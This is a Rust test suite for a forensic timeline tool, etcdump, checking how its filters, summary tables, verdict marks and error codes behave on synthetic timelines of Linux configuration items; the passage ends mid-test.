//! The window and the tables of a timeline, through the binary: what a person or an agent
//! types, what comes back on standard output and standard error, and the exit code.
//! agentc00pr is a shell script that records what it was called with.

use std::path::{Path, PathBuf};
use std::process::{Command, Output};

use etcdump::sheet::err::ErrorCode;

const HEADER: &str = "timestamp,computer,artifact,event_id,state,user,area,path,key,item_type,time_source,size,detail,source_file,hunt,hunt_score,hunt_why,verdict,notes";

fn dir(tag: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!("etcdump_window_{}_{}", tag, std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}

/// The row `i` of the timelines of these tests, as etcdump writes one: an item of a
/// configuration file, a minute after the one before, on two computers; rows 3, 13, 23...
/// are `significant`, 7, 17... `candidate` (as a hunt would leave them); one row in four
/// was recovered from a deleted file, and one in four is under `systemd/system/wants/run.d`.
fn line(i: usize) -> String {
    let computer = if i.is_multiple_of(2) { "WS01" } else { "SRV01" };
    let (hunt, score, why) = match i % 10 {
        3 => ("significant", "87", "rule LNX-RUNS-FROM-TEMP (high): a scheduled, start-up or login item runs a program from a temporary folder [T1053.003]"),
        7 => ("candidate", "41", "rule LNX-USER-CRONTAB (low): a user has a crontab [T1053.003]"),
        _ => ("", "", ""),
    };
    let state = if i % 4 == 1 { "deleted" } else { "live" };
    let area = ["systemd", "cron", "ssh", "systemd", "shell"][i % 5];
    let artifact = if i % 4 == 1 { format!("etc:{area}:deleted") } else { format!("etc:{area}") };
    let item_type = ["directive", "directive", "command", "cron_job", "setting"][i % 5];
    let key = if i % 5 == 4 { "Enabled" } else { "ExecStart" };
    let above = if i.is_multiple_of(4) { "systemd/system/wants/run.d" } else { "var/spool" };
    let ext = if i.is_multiple_of(3) { "run" } else { "svc" };
    let user = if i.is_multiple_of(3) { "alice" } else { "bob" };
    format!(
        "\"2026-11-03T{:02}:{:02}:00.000000Z\",\"{computer}\",\"{artifact}\",0,\"{state}\",\"{user}\",\"{area}\",\"{above}/key{i:04}.{ext}\",\"{key}\",\"{item_type}\",\"modified\",{},\"position={i} | line=1 | file_modified=2026-11-03T00:00:00Z\",\"web01.tar.gz/home/{user}/.profile\",\"{hunt}\",{score},\"{why}\",,",
        i / 60,
        i % 60,
        100 + i
    )
}

fn timeline(dir: &Path, name: &str, rows: usize) -> PathBuf {
    let mut s = String::from(HEADER);
    s.push('\n');
    for i in 0..rows {
        s.push_str(&line(i));
        s.push('\n');
    }
    let p = dir.join(name);
    std::fs::write(&p, s).unwrap();
    p
}

fn bin() -> Command {
    let mut c = Command::new(env!("CARGO_BIN_EXE_etcdump"));
    // nothing of the machine the tests run on decides where agentc00pr is
    c.env_remove("AGENTC00PR_EXE").env_remove("AGENTC00PR_CASE");
    c
}

fn run(args: &[&str]) -> Output {
    bin().args(args).output().expect("etcdump runs")
}

fn err(o: &Output) -> String {
    String::from_utf8_lossy(&o.stderr).to_string()
}

fn out(o: &Output) -> String {
    String::from_utf8_lossy(&o.stdout).to_string()
}

/// A run that must be refused: its exit code and the code its first line starts with.
fn refused(args: &[&str], exit: i32, code: ErrorCode) -> String {
    let o = run(args);
    let said = err(&o);
    assert_eq!(o.status.code(), Some(exit), "{args:?}\n{said}");
    assert!(said.starts_with(&format!("{code}: ")), "{args:?}: expected {code} first in\n{said}");
    assert!(out(&o).is_empty(), "{args:?}: nothing on standard output when refused");
    said
}

fn s(p: &Path) -> &str {
    p.to_str().unwrap()
}

/// The lines of a CSV written to standard output, without its header.
fn rows_of(o: &Output) -> Vec<String> {
    assert!(o.status.success(), "{}", err(o));
    out(o).lines().skip(1).map(str::to_string).collect()
}

/// The verdict and note of each row of a timeline of these tests.
fn marks(p: &Path) -> Vec<(String, String)> {
    std::fs::read_to_string(p)
        .unwrap()
        .lines()
        .skip(1)
        .map(|l| {
            // the last two fields: a note has no comma in these tests
            let mut parts = l.rsplitn(3, ',');
            let note = parts.next().unwrap().trim_matches('"').to_string();
            let verdict = parts.next().unwrap().trim_matches('"').to_string();
            (verdict, note)
        })
        .collect()
}

/// The options this suite is about: the window's, the tables' and the hand-over's.
const OURS: [&str; 43] = [
    "ui",
    "ui-timeline",
    "ui-view",
    "ui-from",
    "ui-to",
    "ui-filter",
    "ui-event",
    "ui-events-file",
    "ui-row",
    "ui-columns",
    "ui-newest-first",
    "ui-agentc00pr",
    "ui-shortcuts",
    "ui-renderer",
    "ui-shot",
    "ui-shot-after",
    "ui-shot-scale",
    "ui-shot-size",
    "ui-max-rows",
    "files-depth",
    "filter-out",
    "density-out",
    "density-bucket",
    "areas-out",
    "rules-out",
    "users-out",
    "files-out",
    "mark",
    "note",
    "mark-all",
    "mark-limit",
    "to-agentc00pr",
    "agentc00pr-name",
    "ui-motion",
    "ui-fresh",
    "use-filter",
    "state",
    "state-part",
    "state-out",
    "list-filters",
    "save-filter",
    "rename-filter",
    "delete-filter",
];

// ------------------------------------------------------------------ the help

#[test]
fn the_help_explains_every_option_of_the_window_and_of_the_tables() {
    let help = out(&run(&["--help"]));
    for heading in ["Window:", "Tables of a timeline:", "agentc00pr:", "What is remembered of a timeline:"] {
        assert!(help.contains(heading), "--help has no section {heading}");
    }
    for option in OURS {
        let at = help.find(&format!("      --{option}")).unwrap_or_else(|| panic!("--help does not list --{option}"));
        let explained: String = help[at..].lines().skip(1).take_while(|l| !l.trim().is_empty()).collect::<Vec<_>>().join(" ");
        assert!(explained.split_whitespace().count() >= 10, "--{option} is explained in a few words only: {explained}");
    }
    // what an agent needs to write a filter and to name a row is in the help itself
    for said in ["TIME,PATH,KEY,COMPUTER,ARTIFACT,DETAIL", "state=live|vss|deleted", "verdict=marked|unmarked|confirmed|suspicious|benign", "path^etc/cron.d", "rule=", "severity=high", "size>1k", "AGENTC00PR_EXE", "--panel investigate --load-all", "ED730 to ED879", "docs/window.md"] {
        assert!(help.contains(said), "--help does not say `{said}`");
    }
    let short = out(&run(&["-h"]));
    for option in OURS {
        assert!(short.contains(&format!("--{option}")), "-h does not list --{option}");
    }
}

#[test]
fn the_codes_are_listed_and_explained_by_the_binary() {
    let all = out(&run(&["--codes"]));
    for code in ErrorCode::ALL {
        assert!(all.contains(&code.to_string()), "--codes does not list {code}");
    }
    let o = run(&["--explain", "ED783"]);
    assert!(o.status.success() && out(&o).contains("ED783_MARKS_FILE_CHANGED"), "{}{}", out(&o), err(&o));
}

// ------------------------------------------------------------------ the rows

#[test]
fn filter_out_writes_the_rows_that_pass_byte_for_byte() {
    let d = dir("filter_out");
    let t = timeline(&d, "t.csv", 120);
    let o = d.join("part.csv");
    let r = run(&["--ui-timeline", s(&t), "--ui-filter", "computer=SRV01 hunt=flagged", "--ui-from", "2026-11-03 01:00", "--filter-out", s(&o)]);
    assert!(r.status.success(), "{}", err(&r));
    assert!(out(&r).is_empty());
    assert!(err(&r).contains("12"), "what was done is said: {}", err(&r));
    let want: Vec<String> = (60..120).filter(|i| matches!(i % 10, 3 | 7)).map(line).collect();
    assert_eq!(std::fs::read_to_string(&o).unwrap(), format!("{HEADER}\n{}\n", want.join("\n")));
    // to standard output: the CSV and nothing else; -q silences what is said
    let r = run(&["-q", "--ui-timeline", s(&t), "--ui-filter", "key0005", "--filter-out", "-"]);
    assert_eq!(out(&r), format!("{HEADER}\n{}\n", line(5)));
    assert!(err(&r).is_empty(), "{}", err(&r));
}

#[test]
fn every_kind_of_term_narrows_the_rows_as_the_help_says() {
    let d = dir("terms");
    let t = timeline(&d, "t.csv", 60);
    let count = |filter: &str| rows_of(&run(&["-q", "--ui-timeline", s(&t), "--ui-filter", filter, "--filter-out", "-"])).len();
    let n = |f: &dyn Fn(usize) -> bool| (0..60).filter(|i| f(*i)).count();
    for (filter, want) in [
        (".run", n(&|i| i % 3 == 0)),
        ("KEY0007", 1),
        ("\"wants/run.d\"", n(&|i| i % 4 == 0)),
        ("execstart", n(&|i| i % 5 != 4)),
        ("\"position=5\"", 11),
        ("user=bob", n(&|i| i % 3 != 0)),
        ("user!=bob", n(&|i| i % 3 == 0)),
        ("-user=bob", n(&|i| i % 3 == 0)),
        ("host=WS01", 30),
        ("type=directive|command", n(&|i| i % 5 < 3)),
        ("artifact=etc:ssh", n(&|i| i % 5 == 2 && i % 4 != 1)),
        ("kind:deleted", n(&|i| i % 4 == 1)),
        ("area=shell", n(&|i| i % 5 == 4)),
        ("area:ss", n(&|i| i % 5 == 2)),
        ("file=var/spool/key0001.svc", 1),
        ("path=VAR/spool/key0001.svc", 0),
        ("state=deleted", n(&|i| i % 4 == 1)),
        ("state=live|vss", n(&|i| i % 4 != 1)),
        ("path^systemd/system", n(&|i| i % 4 == 0)),
        ("path^var/spool/", n(&|i| i % 4 != 0)),
        ("-path^var", n(&|i| i % 4 == 0)),
        ("path:spool", n(&|i| i % 4 != 0)),
        ("key=Enabled", n(&|i| i % 5 == 4)),
        ("name:exec", n(&|i| i % 5 != 4)),
        ("value:file_modified=2026", 60),
        ("time_source=modified", 60),
        ("event_id=0", 60),
        ("size>=150", 10),
        ("size<101", 1),
        ("hunt=flagged", 12),
        ("hunt=significant", 6),
        ("hunt=none", 48),
        ("hunt_score>=50", 6),
        ("why:program", 6),
        ("rule=LNX-RUNS-FROM-TEMP", 6),
        ("rule=lnx-user-crontab", 6),
        ("rule:crontab", 6),
        ("-rule:crontab", 54),
        ("severity=high", 6),
        ("severity=low|medium", 6),
        ("technique=T1053.003", 12),
        ("technique:t1053", 12),
        ("source:bob", n(&|i| i % 3 != 0)),
        ("verdict=unmarked", 60),
        ("verdict=marked", 0),
        ("user=alice type=command -state=deleted", n(&|i| i % 3 == 0 && i % 5 == 2 && i % 4 != 1)),
    ] {
        assert_eq!(count(filter), want, "{filter}");
    }
    // the time range: a day, a minute, both ends in
    let ranged = |from: &str, to: &str| rows_of(&run(&["-q", "--ui-timeline", s(&t), "--ui-from", from, "--ui-to", to, "--filter-out", "-"])).len();
    assert_eq!(ranged("2026-11-03", "2026-11-03"), 60);
    assert_eq!(ranged("2026-11-03 00:10", "2026-11-03 00:19"), 10);
    assert_eq!(ranged("2026-11-03T00:10:00Z", "2026-11-03T00:10:00Z"), 1);
    assert_eq!(ranged("2026-11-04", "2026-11-05"), 0);
}

#[test]
fn rows_named_as_agentc00pr_names_them_are_the_ones_written() {
    let d = dir("events");
    let t = timeline(&d, "t.csv", 60);
    // TIME,PATH,KEY,COMPUTER,ARTIFACT,DETAIL
    let o = run(&["-q", "--ui-timeline", s(&t), "--ui-event", "2026-11-03 00:07:00,var/spool/key0007.svc,ExecStart,SRV01,etc:ssh,position=7 | line=1 | file_modified=2026-11-03T00:00:00Z", "--ui-event", "2026-11-03 00:20:00,,,,,", "--filter-out", "-"]);
    assert_eq!(rows_of(&o), [line(7), line(20)]);
    // a field that does not agree names no row
    let o = run(&["-q", "--ui-timeline", s(&t), "--ui-event", "2026-11-03 00:07:00,var/spool/key0008.svc,,,,", "--filter-out", "-"]);
    assert!(rows_of(&o).is_empty());
    // the computer with its domain: the same row
    let o = run(&["-q", "--ui-timeline", s(&t), "--ui-event", "2026-11-03 00:07:00,,,srv01.corp.test,,", "--filter-out", "-"]);
    assert_eq!(rows_of(&o), [line(7)]);
    // from a file, with comments and empty lines
    let f = d.join("rows.txt");
    std::fs::write(&f, "# picked in agentc00pr\n\n,,Enabled,WS01,,\n").unwrap();
    let o = run(&["-q", "--ui-timeline", s(&t), "--ui-events-file", s(&f), "--filter-out", "-"]);
    assert_eq!(rows_of(&o).len(), (0..60).filter(|i| i % 5 == 4 && i % 2 == 0).count());
    refused(&["--ui-timeline", s(&t), "--ui-event", "not a time,,,,,x", "--filter-out", "-"], 2, ErrorCode::FilterBadEvent);
    refused(&["--ui-timeline", s(&t), "--ui-events-file", s(&d.join("none.txt")), "--filter-out", "-"], 2, ErrorCode::FilterEventsFile);
}

#[test]
fn two_timelines_are_written_as_one_in_time_order() {
    let d = dir("two");
    let a = timeline(&d, "a.csv", 10);
    let b = d.join("b.csv");
    std::fs::write(&b, format!("{HEADER}\r\n{}\r\n", line(4).replace("key0004", "between").replace("00:04:00", "00:04:30"))).unwrap();
    let o = run(&["-q", "--ui-timeline", s(&a), "--ui-timeline", s(&b), "--filter-out", "-"]);
    let rows = rows_of(&o);
    assert_eq!(rows.len(), 11);
    assert!(rows[5].contains("between"), "{rows:?}");
    refused(&["--ui-timeline", s(&a), "--ui-timeline", s(&a), "--filter-out", "-"], 2, ErrorCode::TableGivenTwice);
}

// ------------------------------------------------------------------ the summaries

#[test]
fn the_summaries_are_written_as_the_views_show_them() {
    let d = dir("summaries");
    let t = timeline(&d, "t.csv", 120);
    let o = run(&["-q", "--ui-timeline", s(&t), "--density-out", "-", "--density-bucket", "1h"]);
    assert_eq!(out(&o).lines().collect::<Vec<_>>(), ["bucket_start_utc,bucket_seconds,rows,live,vss,deleted,flagged", "2026-11-03T00:00:00.000000Z,3600,60,45,0,15,12", "2026-11-03T01:00:00.000000Z,3600,60,45,0,15,12"]);
    // the number in a column of a table written, summed over its lines
    let sum = |lines: &[String], col: usize| lines.iter().map(|l| l.split(',').nth(col).unwrap().parse::<u64>().unwrap()).sum::<u64>();
    // the rules that fired: a line a rule, whatever the computer
    let o = run(&["-q", "--ui-timeline", s(&t), "--rules-out", "-"]);
    assert_eq!(out(&o).lines().next().unwrap(), "rule,severity,technique,rows,files,computers,flagged,habitual,deleted,first_utc,last_utc,why");
    assert_eq!(
        rows_of(&o),
        [
            "LNX-RUNS-FROM-TEMP,high,T1053.003,12,12,1,12,0,6,2026-11-03T00:03:00.000000Z,2026-11-03T01:53:00.000000Z,\"a scheduled, start-up or login item runs a program from a temporary folder\"",
            "LNX-USER-CRONTAB,low,T1053.003,12,12,1,12,0,6,2026-11-03T00:07:00.000000Z,2026-11-03T01:57:00.000000Z,a user has a crontab",
        ]
    );
    // the areas of each computer, of the rows the filter leaves only
    let o = run(&["-q", "--ui-timeline", s(&t), "--areas-out", "-", "--ui-filter", "computer=WS01"]);
    assert_eq!(out(&o).lines().next().unwrap(), "computer,area,rows,files,users,deleted,flagged,significant,first_utc,last_utc");
    let lines = rows_of(&o);
    assert_eq!(lines.len(), 4, "systemd, ssh, shell and cron: {lines:?}");
    assert_eq!((sum(&lines, 2), sum(&lines, 3), sum(&lines, 5)), (60, 60, 0), "only the rows the filter leaves; none of WS01 is deleted");
    assert_eq!(lines[0], "WS01,systemd,24,24,2,0,0,0,2026-11-03T00:00:00.000000Z,2026-11-03T01:58:00.000000Z", "the area with most rows first");
    // the accounts: how many rows name each one, and how many of them are cron jobs or shell start-up
    let o = run(&["-q", "--ui-timeline", s(&t), "--users-out", "-"]);
    assert_eq!(out(&o).lines().next().unwrap(), "computer,user,rows,files,keys,sudo,cron,shell,deleted,flagged,first_utc,last_utc");
    let lines = rows_of(&o);
    assert_eq!(lines.len(), 4, "{lines:?}");
    assert_eq!(lines[0], "SRV01,bob,40,40,0,0,8,8,20,16,2026-11-03T00:01:00.000000Z,2026-11-03T01:59:00.000000Z");
    assert_eq!((sum(&lines, 2), sum(&lines, 6), sum(&lines, 7), sum(&lines, 8), sum(&lines, 9)), (120, 24, 24, 30, 24));
    // each file by itself, or the folders so many components from the root
    let files = |depth: &[&str]| {
        let mut args = vec!["-q", "--ui-timeline", s(&t), "--files-out", "-"];
        args.extend(depth);
        let o = run(&args);
        assert_eq!(out(&o).lines().next().unwrap(), "computer,area,path,rows,files,deleted,flagged,significant,first_utc,last_utc");
        rows_of(&o)
    };
    assert_eq!(files(&[]).len(), 120);
    assert_eq!(files(&[])[1], "SRV01,cron,var/spool/key0001.svc,1,1,1,0,0,2026-11-03T00:01:00.000000Z,2026-11-03T00:01:00.000000Z");
    assert_eq!(files(&["--files-depth", "file"]).len(), 120);
    let two = files(&["--files-depth", "2"]);
    assert_eq!(two[0], "SRV01,,var/spool,60,60,30,24,12,2026-11-03T00:01:00.000000Z,2026-11-03T01:59:00.000000Z", "a folder with files of several areas names none");
    assert!(two.iter().all(|l| matches!(l.split(',').nth(2), Some("systemd/system") | Some("var/spool"))), "{two:?}");
    assert_eq!((sum(&two, 3), sum(&two, 4), sum(&two, 5), sum(&two, 6)), (120, 120, 30, 24), "rows, files, deleted and flagged: every row is in one line");
    let run_d: Vec<String> = two.iter().filter(|l| l.contains(",systemd/system,")).cloned().collect();
    assert!(run_d.iter().all(|l| l.starts_with("WS01,")) && sum(&run_d, 3) == 30, "{run_d:?}");
    let one = files(&["--files-depth", "1"]);
    assert_eq!(one.len(), two.len(), "one component less, and the same lines: systemd, var");
    assert!(one.iter().any(|l| l.contains(",var,")) && one.iter().any(|l| l.contains(",systemd,")), "{one:?}");
    refused(&["--ui-timeline", s(&t), "--files-out", "-", "--files-depth", "33"], 2, ErrorCode::ExportBadDepth);
    // all of them in one run, each in its file
    let (a, b, c, u, e) = (d.join("f.csv"), d.join("a.csv"), d.join("r.csv"), d.join("u.csv"), d.join("d.csv"));
    let o = run(&["--ui-timeline", s(&t), "--files-out", s(&a), "--areas-out", s(&b), "--rules-out", s(&c), "--users-out", s(&u), "--density-out", s(&e)]);
    assert!(o.status.success(), "{}", err(&o));
    assert!(a.is_file() && b.is_file() && c.is_file() && u.is_file() && e.is_file());
    assert_eq!(err(&o).lines().filter(|l| l.contains("written to")).count(), 5, "{}", err(&o));
}

/// Each line of a summary says which rows it sums, and the filter the window jumps with
/// finds exactly that many: a rule by its name, an area and an account on their computer,
/// a file by its path, a folder with what is under it.
#[test]
fn the_rows_of_a_line_of_a_summary_are_found_with_a_filter() {
    let d = dir("summary_rows");
    let t = timeline(&d, "t.csv", 120);
    let count = |filter: &str| rows_of(&run(&["-q", "--ui-timeline", s(&t), "--ui-filter", filter, "--filter-out", "-"])).len();
    assert_eq!(count("rule=LNX-RUNS-FROM-TEMP"), 12);
    assert_eq!(count("rule=LNX-USER-CRONTAB"), 12);
    assert_eq!(count("area=systemd computer=SRV01"), 24);
    assert_eq!(count("user=bob computer=SRV01"), 40);
    assert_eq!(count("path=var/spool/key0001.svc computer=SRV01"), 1);
    assert_eq!(count("path^var/spool computer=SRV01"), 60);
    assert_eq!(count("path^systemd/system computer=WS01"), 30);
}

// ------------------------------------------------------------------ the marks

#[test]
fn mark_and_note_write_on_the_rows_that_pass_and_on_no_other() {
    let d = dir("mark");
    let t = timeline(&d, "t.csv", 40);
    let before = std::fs::read_to_string(&t).unwrap();
    let o = run(&["--ui-timeline", s(&t), "--ui-filter", "hunt=significant", "--mark", "confirmed", "--note", "set right before the service was started"]);
    assert!(o.status.success(), "{}", err(&o));
    assert!(err(&o).contains('4'), "{}", err(&o));
    for (i, m) in marks(&t).iter().enumerate() {
        if i % 10 == 3 {
            assert_eq!(m, &("confirmed".to_string(), "set right before the service was started".to_string()), "row {i}");
        } else {
            assert_eq!(m, &(String::new(), String::new()), "row {i}");
        }
    }
    // every other byte of every row is what it was
    for (i, (a, b)) in before.lines().zip(std::fs::read_to_string(&t).unwrap().lines()).enumerate() {
        if i == 0 || (i - 1) % 10 != 3 {
            assert_eq!(a, b, "line {i}");
        } else {
            assert!(b.starts_with(a.trim_end_matches(",,")), "line {i}: {b}");
        }
    }
    // the marks are read back as a filter, and taken off again
    let o = run(&["-q", "--ui-timeline", s(&t), "--ui-filter", "verdict=confirmed note:service", "--filter-out", "-"]);
    assert_eq!(rows_of(&o).len(), 4);
    let o = run(&["-q", "--ui-timeline", s(&t), "--ui-filter", "verdict=marked", "--mark", "none", "--note", ""]);
    assert!(o.status.success(), "{}", err(&o));
    assert_eq!(std::fs::read_to_string(&t).unwrap(), before, "the file is as etcdump wrote it");
    assert_eq!(std::fs::read_dir(&d).unwrap().count(), 1, "no temporary file is left beside it");
}

#[test]
fn what_is_wrong_with_a_mark_is_said_with_its_code_and_nothing_is_written() {
    let d = dir("mark_wrong");
    let t = timeline(&d, "t.csv", 40);
    let before = std::fs::read_to_string(&t).unwrap();
    refused(&["--ui-timeline", s(&t), "--mark", "benign"], 2, ErrorCode::MarksNoFilter);
    refused(&["--ui-timeline", s(&t), "--ui-filter", "user=bob", "--mark", "guilty"], 2, ErrorCode::MarksBadVerdict);
    refused(&["--ui-timeline", s(&t), "--ui-filter", "user=bob", "--note", &"x".repeat(4001)], 2, ErrorCode::MarksNoteTooLong);
    refused(&["--ui-timeline", s(&t), "--ui-filter", "user=bob", "--note", "two\nlines"], 2, ErrorCode::MarksNoteLineBreak);
    refused(&["--ui-timeline", s(&t), "--ui-filter", "user=nobody", "--mark", "benign"], 1, ErrorCode::MarksNoRows);
    refused(&["--ui-timeline", s(&t), "--ui-filter", "user=bob", "--mark", "benign", "--mark-limit", "5"], 1, ErrorCode::MarksTooMany);
    refused(&["--ui-timeline", s(&t), "--mark-all"], 2, ErrorCode::MarksNothingAsked);
    assert_eq!(std::fs::read_to_string(&t).unwrap(), before);
    // with --mark-all, every row
    let o = run(&["-q", "--ui-timeline", s(&t), "--mark", "benign", "--mark-all"]);
    assert!(o.status.success(), "{}", err(&o));
    assert!(marks(&t).iter().all(|m| m.0 == "benign"));
}

#[cfg(unix)]
#[test]
fn a_timeline_that_cannot_be_written_is_said_and_left_as_it_was() {
    use std::os::unix::fs::PermissionsExt;
    let d = dir("mark_readonly");
    let t = timeline(&d, "t.csv", 10);
    let before = std::fs::read_to_string(&t).unwrap();
    std::fs::set_permissions(&d, std::fs::Permissions::from_mode(0o555)).unwrap();
    let o = run(&["--ui-timeline", s(&t), "--ui-filter", "user=bob", "--mark", "benign"]);
    std::fs::set_permissions(&d, std::fs::Permissions::from_mode(0o755)).unwrap();
    assert_eq!(o.status.code(), Some(3), "{}", err(&o));
    assert!(err(&o).contains("ED784_MARKS_SAVE_FAILED") || err(&o).contains("ED785_MARKS_READ_ONLY"), "{}", err(&o));
    assert_eq!(std::fs::read_to_string(&t).unwrap(), before);
}

// ------------------------------------------------------------------ what is refused

#[test]
fn a_timeline_that_cannot_be_read_is_said_with_its_code() {
    let d = dir("unreadable");
    let none = d.join("none.csv");
    refused(&["--ui-timeline", s(&none), "--filter-out", "-"], 1, ErrorCode::TableNotFound);
    refused(&["--ui-timeline", s(&d), "--filter-out", "-"], 1, ErrorCode::TableIsDirectory);
    refused(&["--filter-out", "-"], 2, ErrorCode::TableNoneGiven);
    let write = |name: &str, bytes: &[u8]| {
        let p = d.join(name);
        std::fs::write(&p, bytes).unwrap();
        p
    };
    refused(&["--ui-timeline", s(&write("empty.csv", b"")), "--filter-out", "-"], 1, ErrorCode::TableEmpty);
    refused(&["--ui-timeline", s(&write("two.csv", b"name,value\nx,1\n")), "--filter-out", "-"], 1, ErrorCode::TableColumnCount);
    let other: Vec<String> = (0..19).map(|i| format!("column{i}")).collect();
    refused(&["--ui-timeline", s(&write("other.csv", format!("{}\n", other.join(",")).as_bytes())), "--filter-out", "-"], 1, ErrorCode::TableNotEtcdump);
    refused(&["--ui-timeline", s(&write("bin.csv", &[0u8, 159, 146, 150, 0, 1, 2, 3, 0, 0])), "--filter-out", "-"], 1, ErrorCode::TableBinary);
    refused(&["--ui-timeline", s(&write("lines.jsonl", b"{\"timestamp\":\"2026-11-03T00:00:00Z\"}\n")), "--filter-out", "-"], 1, ErrorCode::TableIsJson);
    refused(&["--ui-timeline", s(&write("summary.csv", b"computer,area,path,rows,files,deleted,flagged,significant,first_utc,last_utc\n")), "--filter-out", "-"], 1, ErrorCode::TableIsSummary);
    let cut = write("cut.csv", format!("{HEADER}\nonly,three,fields\n").as_bytes());
    refused(&["--ui-timeline", s(&cut), "--filter-out", "-"], 1, ErrorCode::TableRowColumns);
    let t = timeline(&d, "t.csv", 30);
    refused(&["--ui-timeline", s(&t), "--ui-max-rows", "10", "--filter-out", "-"], 1, ErrorCode::TableTooLarge);
    // a row that lost its columns among good ones, and a time that cannot be read: said, and the rest is written
    let mut text = std::fs::read_to_string(&t).unwrap();
    text.push_str("cut,short\n");
    text.push_str(&line(31).replace("2026-11-03T00:31:00.000000Z", "yesterday"));
    text.push('\n');
    std::fs::write(&t, text).unwrap();
    let o = run(&["--ui-timeline", s(&t), "--filter-out", "-"]);
    assert_eq!(rows_of(&o).len(), 31);
    assert!(err(&o).contains("ED737_TABLE_ROW_COLUMNS") && err(&o).contains("ED743_TABLE_ROW_TIME"), "{}", err(&o));
}

#[test]
fn a_filter_that_cannot_be_read_is_exit_2_with_its_code() {
    let d = dir("bad_filter");
    let t = timeline(&d, "t.csv", 10);
    for (filter, code) in [
        ("usr=x", ErrorCode::FilterUnknownColumn),
        ("path:\"unclosed", ErrorCode::FilterUnterminatedQuote),
        ("size>big", ErrorCode::FilterBadNumber),
        ("user=", ErrorCode::FilterEmptyValue),
        ("user>bob", ErrorCode::FilterBadOperator),
        ("area^ssh", ErrorCode::FilterBadOperator),
        ("severity=awful", ErrorCode::FilterBadSeverity),
        ("state=gone", ErrorCode::FilterBadState),
        ("hunt=odd", ErrorCode::FilterBadHunt),
        ("verdict=maybe", ErrorCode::FilterBadVerdict),
        ("timestamp=2026-11-03", ErrorCode::FilterTimeColumn),
    ] {
        refused(&["--ui-timeline", s(&t), "--ui-filter", filter, "--filter-out", "-"], 2, code);
    }
    let long = "a ".repeat(40_000);
    refused(&["--ui-timeline", s(&t), "--ui-filter", &long, "--filter-out", "-"], 2, ErrorCode::FilterTooLong);
    refused(&["--ui-timeline", s(&t), "--ui-from", "soon", "--filter-out", "-"], 2, ErrorCode::FilterBadTime);
    refused(&["--ui-timeline", s(&t), "--ui-from", "2026-11-04", "--ui-to", "2026-11-03", "--filter-out", "-"], 2, ErrorCode::FilterTimeOrder);
}

#[test]
fn an_output_that_cannot_be_is_said_with_its_code() {
    let d = dir("bad_output");
    let t = timeline(&d, "t.csv", 10);
    std::fs::create_dir(d.join("taken")).unwrap();
    for option in ["--filter-out", "--density-out", "--files-out", "--areas-out", "--rules-out"] {
        refused(&["--ui-timeline", s(&t), option, s(&d.join("taken"))], 3, ErrorCode::ExportWriteFailed);
        refused(&["--ui-timeline", s(&t), option, s(&t)], 2, ErrorCode::ExportOverInput);
    }
    assert_eq!(std::fs::read_to_string(&t).unwrap().lines().count(), 11, "the timeline was not written over");
    refused(&["--ui-timeline", s(&t), "--density-out", "-", "--density-bucket", "fortnight"], 2, ErrorCode::ExportBadBucket);
    refused(&["--ui-timeline", s(&t), "--files-out", "-", "--files-depth", "deep"], 2, ErrorCode::ExportBadDepth);
    refused(&["--ui-timeline", s(&t), "--files-out", "-", "--files-depth", "33"], 2, ErrorCode::ExportBadDepth);
}

#[test]
fn options_that_do_not_go_together_are_exit_2_with_their_code() {
    let d = dir("conflicts");
    let t = timeline(&d, "t.csv", 10);
    for args in [
        vec!["--ui", "-d", s(&d)],
        vec!["--ui", "--ui-timeline", s(&t), "-o", "out"],
        vec!["--ui", "--ui-timeline", s(&t), "--json"],
        vec!["--ui", "--ui-timeline", s(&t), "--area", "systemd"],
        vec!["--ui", "--ui-timeline", s(&t), "--since", "2026-11-01"],
        vec!["--ui", "--ui-timeline", s(&t), "--filter-out", "-"],
        vec!["--ui", "--ui-timeline", s(&t), "--mark", "benign"],
        vec!["--ui", "--ui-timeline", s(&t), "--to-agentc00pr", "case"],
        vec!["--ui-timeline", s(&t), "--filter-out", "-", "-d", s(&d)],
        vec!["--ui-timeline", s(&t), "--to-agentc00pr", "case", "--ui-filter", "x"],
        vec!["--ui-timeline", s(&t), "--to-agentc00pr", "case", "--rules-out", "-"],
    ] {
        refused(&args, 2, ErrorCode::WindowConflict);
    }
    for args in [
        vec!["--ui-view", "areas"],
        vec!["--ui-row", "3", "--ui-timeline", s(&t), "--filter-out", "-"],
        vec!["--ui-shot", "x.png"],
        vec!["--ui-shortcuts"],
        vec!["--ui-timeline", s(&t)],
        vec!["--ui-filter", "x"],
        vec!["--files-depth", "2"],
        vec!["--agentc00pr-name", "x"],
    ] {
        refused(&args, 2, ErrorCode::WindowOptionNeedsUi);
    }
}

#[cfg(feature = "ui")]
#[test]
fn what_is_wrong_with_an_option_of_the_window_is_said_before_it_opens() {
    let d = dir("window_options");
    let t = timeline(&d, "t.csv", 10);
    let png = d.join("x.png");
    let with = |extra: &[&str], code: ErrorCode| {
        let mut args = vec!["--ui", "--ui-timeline", s(&t), "--ui-renderer", "picture", "--ui-shot", s(&png)];
        args.extend(extra);
        refused(&args, 2, code);
    };
    with(&["--ui-view", "graph"], ErrorCode::WindowBadView);
    with(&["--ui-view", "hunt"], ErrorCode::WindowBadView);
    with(&["--ui-columns", "time,colour"], ErrorCode::WindowBadColumns);
    with(&["--ui-shot-size", "10x10"], ErrorCode::WindowBadShotSize);
    with(&["--ui-shot-size", "wide"], ErrorCode::WindowBadShotSize);
    with(&["--ui-shot-scale", "9"], ErrorCode::WindowBadShotSize);
    with(&["--ui-shot-after", "9999"], ErrorCode::WindowBadShotSize);
    with(&["--files-depth", "0x"], ErrorCode::ExportBadDepth);
    with(&["--ui-filter", "usr=x"], ErrorCode::FilterUnknownColumn);
    with(&["--ui-event", "not a time,,,,,x"], ErrorCode::FilterBadEvent);
    refused(&["--ui", "--ui-timeline", s(&t), "--ui-renderer", "metal"], 2, ErrorCode::WindowBadRenderer);
    refused(&["--ui", "--ui-timeline", s(&t), "--ui-renderer", "picture"], 2, ErrorCode::WindowPictureNeedsShot);
    refused(&["--ui", "--ui-timeline", s(&t), "--ui-timeline", s(&t), "--ui-renderer", "picture", "--ui-shot", s(&png)], 2, ErrorCode::TableGivenTwice);
    refused(&["--ui", "--ui-timeline", s(&d.join("none.csv")), "--ui-renderer", "picture", "--ui-shot", s(&png)], 1, ErrorCode::TableNotFound);
    assert!(!png.exists(), "no picture was written by a run that was refused");
